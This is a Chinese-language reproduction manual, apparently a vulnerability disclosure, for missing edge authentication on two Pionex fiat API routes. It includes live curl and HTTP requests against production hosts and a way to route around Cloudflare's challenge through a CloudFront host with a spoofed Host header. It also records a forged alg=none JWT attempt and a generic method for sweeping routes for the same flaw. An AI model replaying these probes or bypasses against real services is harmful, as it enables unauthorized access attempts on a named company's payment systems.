# Pionex fiat 资金接口 APISIX 边缘鉴权按 (path,method) 漏配 —— 复现手册

## 一、结论

两条资金类路由的边缘鉴权插件（APISIX auth）未生效，匿名请求越过边缘层直达 Go 业务 handler，返回 HTTP 200 + 内部错误码：

| # | 入口 | 方法 | 匿名回显 |
|---|------|------|----------|
| 1 | `www.pionex.com/fiat-api/vs-sx/v1/account/transferOut` | POST | 200 `{"code":510001,"message":"P_CARD_PARAMETER_ERROR no Authorization","reason":"P_CARD_PARAMETER_ERROR"}` |
| 2 | `pay.pionex.com/fiat-union/common/get_withdraws` | GET | 200 `{"code":510002,"message":"FIAT_PARAMETER_ERROR\|no Authorization","reason":"P_TRANSFER_FIAT_PARAMETER_ERROR"}` |

handler 自身仍执行完整 JWT 校验，因此**不泄露业务数据、不可提交转账/提现**。影响 = 非预期接口可达 + 内部错误码/reason 串泄露 + 路由门禁配置漂移。

## 二、前置

- 无需账号 / token / Cookie（全程匿名）。
- www 侧必须经 `br.pionex.com:443`（CloudFront）回源，并显式置 `Host: www.pionex.com`；直连 `https://www.pionex.com` 会吃 Cloudflare 托管质询（403 + `cf-mitigated: challenge`）。
- pay 侧可直连 `pay.pionex.com`。
- 带浏览器等价 `Sec-Fetch-Site/Mode/Dest`；单线程 ≥2.5s/发。
- 本机有系统代理时加 `--noproxy '*'`，否则出口 IP 变化会引入假阴性。

## 三、复现步骤

### 1) www 侧：边缘门禁未生效

```http
POST /fiat-api/vs-sx/v1/account/transferOut HTTP/2
Host: www.pionex.com
Content-Type: application/json
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty

{}
```

```http
HTTP/2 200
server: APISIX/3.13.0
x-envoy-upstream-service-time: 0
content-length: 127

{"code":510001,"message":"P_CARD_PARAMETER_ERROR no Authorization","reason":"P_CARD_PARAMETER_ERROR","timestamp":...}
```

curl 等价：

```bash
curl -sS -D - --noproxy '*' https://br.pionex.com/fiat-api/vs-sx/v1/account/transferOut \
  -H 'Host: www.pionex.com' \
  -H 'Content-Type: application/json' \
  -H 'Sec-Fetch-Site: same-origin' -H 'Sec-Fetch-Mode: cors' -H 'Sec-Fetch-Dest: empty' \
  --data '{}'
```

补最小合成字段（不改判定，只证明 handler 参数校验顺序）：

```json
{"amount":"1","coin":"USDT","from":"spot","to":"card","card_id":"00000000-0000-0000-0000-000000000000"}
```

仍返回同 code 510001 + `no Authorization`（稳定复现，体 sha16 `c5655ddb7efa314a`）。

### 2) pay 侧：同族路由同样漏配

```http
GET /fiat-union/common/get_withdraws HTTP/2
Host: pay.pionex.com
Accept: application/json
```

```http
HTTP/2 200
x-envoy-upstream-service-time: 1

{"code":510002,"message":"FIAT_PARAMETER_ERROR|no Authorization","reason":"P_TRANSFER_FIAT_PARAMETER_ERROR","timestamp":...}
```

### 3) 对照组（必做）：同族写接口门禁正常

```http
POST /wallet-api/v1/withdraw/ HTTP/2
Host: www.pionex.com
Content-Type: application/json

{}
```

```http
HTTP/2 401
{"code":40101631,"message":"empty token","data":null}
```

→ 401 `empty token` 说明边缘插件在位；上面的 200 + `no Authorization` 说明插件没跑、是 handler 在兜。两者对照即可坐实「按 (path,method) 的漏配」，而非全站放行。

## 四、判据速查

| 回显 | 含义 | 动作 |
|------|------|------|
| 200 + JSON `code:510001/510002` + message 含 `no Authorization` | 边缘插件未覆盖，请求已到 Go handler，被 handler JWT 校验挡住 | 记为门禁漏配（本条） |
| 401 + `empty token` / `40101631` / `40101630` / `40100203` | 边缘插件在位 | 停止，别当漏洞 |
| 200 + text/html，且 sha 与随机未注册路径相同 | SPA catch-all 假阳性 | 用 POST 重测或放弃 |
| 404 + 36B `{"error_msg":"404 Route Not Found"}` | APISIX 无该路由 | 路径/方法写错 |
| 404 + 18B `404 page not found` | APISIX 有路由但 Go 无 handler | 不是目标 |

## 五、利用尝试与边界（已验证不可推进）

| # | 尝试 | 回显 | 判定 |
|---|------|------|------|
| 1 | 匿名空 body | `510001 ... no Authorization` | 仅错误码 |
| 2 | `Authorization: Bearer test` | `token contains an invalid number of segments` | handler 先做 JWT 解析，未进入业务 |
| 3 | alg=none 伪造（`{"alg":"none"}` + `{"uid":1,"userId":1,"exp":2000000000}` + 空签名） | `'none' signature type is not allowed` | golang-jwt 显式拒绝 none |
| 4 | 空 `Authorization;` 头 | `no Authorization` | 与 #1 无差异 |

两条路由均未取到任何用户身份 / 余额 / 卡号 / 提现记录，未产生状态变更。

## 六、根因与修复

- 根因：APISIX 鉴权插件按 (path, method) 字面绑定，路由表与后端 handler 清单不同步，边缘与 handler 出现双轨鉴权。
- 修复：① 两条路由纳入与同族写接口一致的插件作用域（按前缀/服务名绑定，不要逐条枚举）；② CI 中 diff APISIX 路由表与后端 API 清单；③ 匿名请求统一收敛为 401，不回显内部 reason 串与参数校验细节。

## 七、同源手法

- 同根因不同服务：`/trading_bot_api/v1/compensation_activity/{id}/` 参数化路由漏配（见 kb 条目 `pionex-trading-bot-api-compensation-activity-param-route-aut`）。
- 同 510001 应用层签名但为覆盖面阴性判型：见 kb 条目 `pionex-priority-pay-族跨-vhost-base-鉴权覆盖面阴性-唯一挂载点-pay-www-均应用层`。
- 通用套路：任何「边缘 401 empty token」与「200 + 内部错误码」并存的路由族，逐 (path, method) 配对打一遍，用同族已知受保护叶做对照。
